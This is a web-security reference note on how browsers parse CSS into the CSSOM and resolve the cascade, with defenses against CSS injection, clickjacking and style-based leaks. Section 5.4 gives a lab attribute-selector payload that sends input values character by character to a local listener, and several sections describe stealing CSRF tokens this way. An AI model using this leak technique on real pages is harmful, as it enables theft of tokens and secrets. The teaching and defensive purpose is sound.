---
title: CSSOM and Styling
aliases:
  - CSS Object Model and Styling
  - CSSOM
tags:
  - web-security
  - web-fundamentals
  - browser
  - css
type: concept
status: reviewed
created: 2026-11-26
updated: 2026-11-26
---

# CSSOM and Styling

> [!info]+ Key idea
>
> The browser parses CSS into a CSS Object Model and resolves which rules apply to each element through selector matching and the cascade. CSS is more than decoration: it can trigger network requests and expose data through timing, so attacker-controlled styles can become a security issue.

## 1. Introduction and Fundamentals

Cascading Style Sheets, abbreviated CSS, describes how HTML elements should look. A browser reads CSS rules, computes which rule wins for each property, and applies the result. The internal representation is the CSS Object Model, abbreviated CSSOM.

A CSS rule has a selector and a declaration block. The selector chooses elements; the declarations set properties such as color and margin. When several rules set the same property, the cascade decides which value applies based on importance, specificity, and source order.

Styling matters in web security for three reasons. First, CSS is render-blocking, so it affects when content appears. Second, CSS can cause network requests through properties such as `background-image`, which an attacker may use to leak information. Third, CSS interacts with the DOM through selectors, so a value placed into a style attribute can change which elements match.

Key terms include selector (a pattern that matches elements), specificity (a measure of a selector's priority), cascade (the process of resolving conflicting declarations), computed style (the final value of a property for an element), and media query (a rule that applies only under certain conditions such as screen width).

## 2. From CSS Text to Computed Style

The following diagram shows the styling stages.

```mermaid
flowchart TD
  A["CSS bytes"] --> B["Tokenizer and parser"]
  B --> C["CSSOM rule tree"]
  D["DOM tree"] --> E["Selector matching"]
  C --> E
  E --> F["Cascade resolves conflicts"]
  F --> G["Computed style per element"]
  G --> H["Render tree uses styles"]
```

In the diagram, CSS text is parsed into a rule tree. The browser matches those rules against DOM elements. The cascade resolves conflicts and produces a computed style for each element. The render tree then uses those styles.

### 2.1 Parsing CSS

The tokenizer splits CSS into tokens such as identifiers, strings, and delimiters. The parser builds rules with selectors and declarations. Invalid declarations are discarded according to error recovery rules.

### 2.2 Selector Matching

The browser tests each selector against elements. Simple selectors match tag names, classes, or identifiers. Combinators express relationships such as parent and child. Attribute selectors match attribute values, which is where data leakage becomes possible.

### 2.3 The Cascade

Specificity is commonly written as three numbers counting identifiers, classes, and element names. A rule with more specific selectors wins. Inline styles have higher priority than stylesheet rules. An `!important` declaration overrides normal declarations. Understanding this order helps explain why an attacker who controls a style attribute can override page rules.

### 2.4 Computed Values

Properties are inherited from parents when not set directly. Relative units such as `em` are resolved to absolute pixels. The final result is the computed style, which the layout and paint stages use.

## 3. Technical Internals

### 3.1 CSS Causes Requests

Properties such as `background-image`, `@font-face`, and `@import` cause network requests. An attacker who can inject CSS can make the browser request a URL that includes data from the page. Attribute selectors can test a value and request a different URL depending on whether a condition is true, which leaks one bit at a time.

### 3.2 Content Security Policy for Styles

The `style-src` directive controls which stylesheets and inline styles may load. A strict policy blocks inline style attributes and blocks external styles from untrusted origins. Nonces or hashes can allow specific inline blocks.

### 3.3 Media Queries and Side Channels

Media queries depend on properties such as viewport size. An attacker can sometimes use them to infer information about a page rendered in an iframe. Browsers have added protections for some cross-origin cases, but the topic shows that styling can be an information channel.

### 3.4 CSS Injection versus XSS

CSS injection is not the same as cross-site scripting. CSS does not execute JavaScript in modern browsers. However, it can deface a page, track user actions, or leak data through requests. Treating it as harmless is a mistake.

## 4. Security Analysis

### 4.1 Threat Model

The attacker controls a style attribute, a stylesheet URL, or part of a CSS rule. Their goal is to change the appearance of the page, observe data through selectors and requests, or bypass a visual control that users rely on for trust.

### 4.2 Common Vulnerabilities

Style attribute injection occurs when an application inserts untrusted text into a `style` attribute. Selector-based leakage occurs when an attacker can test hidden values such as a CSRF token character by character. UI redressing uses styles to overlay or hide interface elements, which can mislead users into clicking something else.

### 4.3 Detection and Prevention

Detection reviews where user data reaches style attributes and checks CSP reports. Prevention uses a strict `style-src` policy, avoids placing untrusted data in style attributes, and uses structural defenses such as `frame-ancestors` against clickjacking.

## 5. Practical Implementation

### 5.1 A Vulnerable and Secure Style Write

The vulnerable example inserts user data into a style attribute.

```html
<div style="color: USER_COLOR">Profile</div>
```

The secure example uses a fixed set of classes.

```html
<div class="profile theme-dark">Profile</div>
```

Purpose: remove attacker control over CSS syntax. A class is chosen from an allowlist on the server. The user never supplies raw style text. Dependencies: CSS classes defined in a stylesheet. Expected behavior: only approved colors appear. Security implication: an allowlist eliminates selector injection through style text. Verification: pass a value containing a URL function and confirm it is ignored.

### 5.2 A Strict Style CSP

```http
Content-Security-Policy: default-src 'self'; style-src 'self'; object-src 'none'
```

Purpose: allow stylesheets from the same origin and block inline styles. The `style-src` directive governs style sources. Dependencies: a server that sends the header. Expected behavior: an injected style attribute is not applied. Verification: check the browser console for a violation report.

### 5.3 Reading Computed Style Safely

```javascript
const el = document.getElementById('status');
const color = getComputedStyle(el).color;
console.log(color);
```

Purpose: read the final computed value of a property. `getComputedStyle` returns the resolved style after the cascade. Dependencies: a browser DOM. Expected output is a color value. Security implication: computed values can reveal information about the page state, so scripts should not expose them to untrusted origins. Verification: compare with the stylesheet declaration.

### 5.4 A Selector Leak Example in a Lab

```css
input[value^="a"] { background: url("https://127.0.0.1:9000/leak?a"); }
```

Purpose: illustrate how a selector can leak a value through a request. If the input value starts with `a`, the browser requests the URL. An attacker who controls the stylesheet can test characters one at a time. Dependencies: a lab page and a local listener. Security implication: never allow untrusted CSS near sensitive values. Verification: confirm the request appears only when the condition holds.

## 6. Advanced Topics

### 6.1 CSS Sandboxing

Some designs render user-created CSS in a sandboxed iframe on a separate origin. This limits what the styles can affect. It is used in email clients and rich content editors.

### 6.2 Style Recalculation Cost

Changing a class on a parent can invalidate styles for many descendants. Frequent recalculation consumes CPU and can be abused for denial of service. Limiting the scope of dynamic styling improves both performance and resilience.

### 6.3 Accessibility and Security

CSS can hide content visually while leaving it in the accessibility tree. Security-sensitive interfaces should not rely on visual hiding alone, because assistive technology and automated tools may still perceive the content.

## 7. Common Mistakes and Misconceptions

Believing CSS cannot cause network requests is wrong. Several properties do.

Treating CSS injection as harmless ignores leakage and UI redressing.

Using inline styles with user data bypasses a strict CSP.

Assuming the cascade is obvious ignores specificity surprises.

## 8. Worked Example: Reviewing a Theme Feature

### 8.1 The Scenario

A profile page lets users choose a theme color. The implementation must not allow arbitrary CSS.

### 8.2 The Secure Implementation

```python
ALLOWED = {"blue": "#1e5aa8", "green": "#267a45"}

def theme_css(choice):
    color = ALLOWED.get(choice, "#333333")
    return f".profile {{ color: {color}; }}"
```

Purpose: map a user choice to a fixed value from an allowlist. Unknown choices fall back to a safe default. Dependencies: Python. Expected behavior: the generated CSS contains only approved colors. Security implication: the user cannot inject selectors or URLs. Verification: pass a choice containing a URL and confirm the fallback is used.

### 8.3 Review Checklist

- Is user data kept out of style attributes?
- Is `style-src` restricted?
- Are inline styles allowed only with nonces or hashes?
- Can any selector test a sensitive value?
- Are UI controls resistant to overlay attacks?

> [!note+] CSS is input too
>
> Any style text that originates from a user is untrusted input and belongs in the same review process as form data.

## 9. Applied Styling Analysis

### 9.1 Inspecting Computed Styles

```javascript
const el = document.querySelector('.profile');
const style = getComputedStyle(el);
console.log('color:', style.color);
console.log('display:', style.display);
```

Purpose: read the final values after selector matching and the cascade. `getComputedStyle` returns a live object with resolved values. Dependencies: a browser DOM. Expected output is illustrative values. Security implication: computed styles can reveal state that a page intended to hide, such as whether an element is displayed. Verification: toggle a class and re-read the value.

### 9.2 Specificity in Practice

```css
.profile { color: blue; }
#main .profile { color: green; }
.profile { color: red !important; }
```

Purpose: show how specificity and importance decide the winner. The identifier selector outranks the class selector. The `!important` declaration overrides both. Dependencies: a browser. Expected behavior: the text is red. Verification: remove the important declaration and confirm the color changes to green.

### 9.3 Style Sources and Trust

| Source | Trust level | CSP directive |
|---|---|---|
| Same-origin stylesheet | Trusted | style-src 'self' |
| Inline style attribute | Untrusted if user-influenced | Blocked unless unsafe-inline |
| Third-party stylesheet | External trust | Must be explicitly allowed |
| User-supplied style text | Untrusted | Avoid or sanitize |

### 9.4 Auditing a Style Sink

Search application code for string concatenation into `style` attributes and for assignments to `cssText`. Each is a place where untrusted input could alter selectors or URLs. Replace them with class toggles chosen from an allowlist.

```javascript
element.classList.toggle('highlight', isActive);
```

Purpose: change appearance through a controlled class name. `classList.toggle` adds or removes a predefined class. Dependencies: a browser DOM. Expected behavior: the element gains or loses the class. Security implication: the user cannot inject CSS syntax through a boolean value. Verification: confirm no inline style attribute is created.

### 9.5 Side-Channel Awareness

A selector that matches a hidden value can trigger a request. Testing one character at a time can recover a secret. Defenses include keeping secrets out of attributes, avoiding user-controlled stylesheets near sensitive pages, and using a strict CSP.

> [!note+] CSS is evaluated continuously
>
> A style change can re-run selector matching across many elements. Keeping dynamic styling narrow improves both security and performance.

## 10. Cross-Cutting Considerations

### 10.1 Style as a Side Channel

A CSS rule can test a value and trigger a request. If the value is secret, the attacker learns one piece of it each time a rule matches. This works when the attacker controls a stylesheet applied to a page that contains the secret in an attribute or value. The attack is slow but reliable, and it does not require JavaScript. Defenses include keeping secrets out of attributes, using a strict CSP, and isolating sensitive pages from user styles.

### 10.2 UI Redressing

Styles can hide, move, or transparently overlay interface elements. A user may believe they are clicking one control while actually activating another. This class of attack is called clickjacking. Server-side defenses include `frame-ancestors` in CSP, which prevents the page from being embedded. Client-side defenses include confirming sensitive actions with a fresh dialog or token.

### 10.3 Third-Party Styles

A stylesheet from another origin can change the appearance of the page and issue requests. Modern browsers limit some cross-origin style behavior, but a third-party stylesheet still belongs in the trust inventory. Pin it with subresource integrity where possible, and review it when the provider changes.

### 10.4 Performance and Security

Selector matching scales with the number of elements and the complexity of selectors. An attacker who can add many elements or complex styles can slow the page. Limiting the depth and size of user content reduces both rendering cost and attack surface.

### 10.5 Review Checklist

- Are user values kept out of style attributes?
- Is style-src restricted in CSP?
- Are third-party stylesheets pinned?
- Can any selector test a sensitive value?
- Is frame-ancestors set to prevent embedding?
- Are inline styles minimized?

| Risk | Control |
|---|---|
| Selector leakage | Keep secrets out of attributes |
| UI redressing | frame-ancestors and confirmation steps |
| Style injection | Allowlisted classes |
| Third-party change | Subresource integrity |

> [!note+] Styling is evaluated by the browser, not by the server
>
> A server-side string check cannot predict how a selector will match the final DOM.

### 10.6 Closing Notes

Style review is often neglected because CSS is perceived as presentation only. The examples in this note show that it can issue requests, test values, and change what users believe they are clicking. Those capabilities belong in the same threat model as JavaScript and network requests.

A practical rule is to keep untrusted data away from every CSS syntax position. Use classes instead of inline declarations, avoid building selectors from user input, and let a Content Security Policy decide which stylesheets may load. When rich user styling is a product requirement, render it in an isolated frame on a separate origin so a mistake cannot affect the main application.

Finally, remember that computed styles are observable from script. Code that exposes computed values to other origins, or that places secrets in attributes where selectors can test them, creates a leak that does not require JavaScript injection to exploit.

Periodic review of where style text originates is worthwhile. A new component may introduce an inline style without anyone noticing until a CSP report arrives. Keeping that review short and regular prevents gradual drift.

## 11. Summary

CSS is parsed into a CSSOM, matched against the DOM, and resolved through the cascade into computed styles. CSS can trigger requests and leak values through attribute selectors, so it is security-relevant. Avoid user-controlled style text, use a strict `style-src` policy, and treat CSS injection as a real issue. A theme allowlist shows the practical pattern.

## References

- [CSS Cascading and Inheritance Level 4](https://www.w3.org/TR/css-cascade-4/) — W3C. Accessed 2026-11-26.
- [CSS Syntax Module Level 3](https://www.w3.org/TR/css-syntax-3/) — W3C. Accessed 2026-11-26.
- [MDN: CSS Object Model](https://developer.mozilla.org/en-US/docs/Web/API/CSS_Object_Model) — Mozilla. Accessed 2026-11-26.
- [MDN: style-src](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/style-src) — Mozilla. Accessed 2026-11-26.
